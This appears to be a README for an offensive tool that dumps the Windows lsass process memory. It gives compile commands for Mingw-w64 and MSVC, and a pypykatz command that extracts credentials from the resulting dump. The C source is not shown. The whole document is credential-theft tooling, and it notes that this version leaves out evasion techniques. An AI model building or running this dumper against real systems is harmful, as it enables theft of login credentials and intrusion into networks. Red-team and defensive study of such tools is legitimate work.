# minidump

Traditional minidump for lsass process (without evasion techniques).

# Compile

## Mingw-w64

```bash
x86_64-w64-mingw32-gcc main.c -o mini.exe -l dbghelp -O2 -flto -fdata-sections -ffunction-sections -Wl,--gc-sections -s
```

## MSVC

```cmd
cl main.c /Fe:mini.exe /O2 /GL /Gy /link /OPT:REF /OPT:ICF dbghelp.lib
```

# Read lsass minidump

```bash
pypykatz lsa minidump lsass.dmp
```
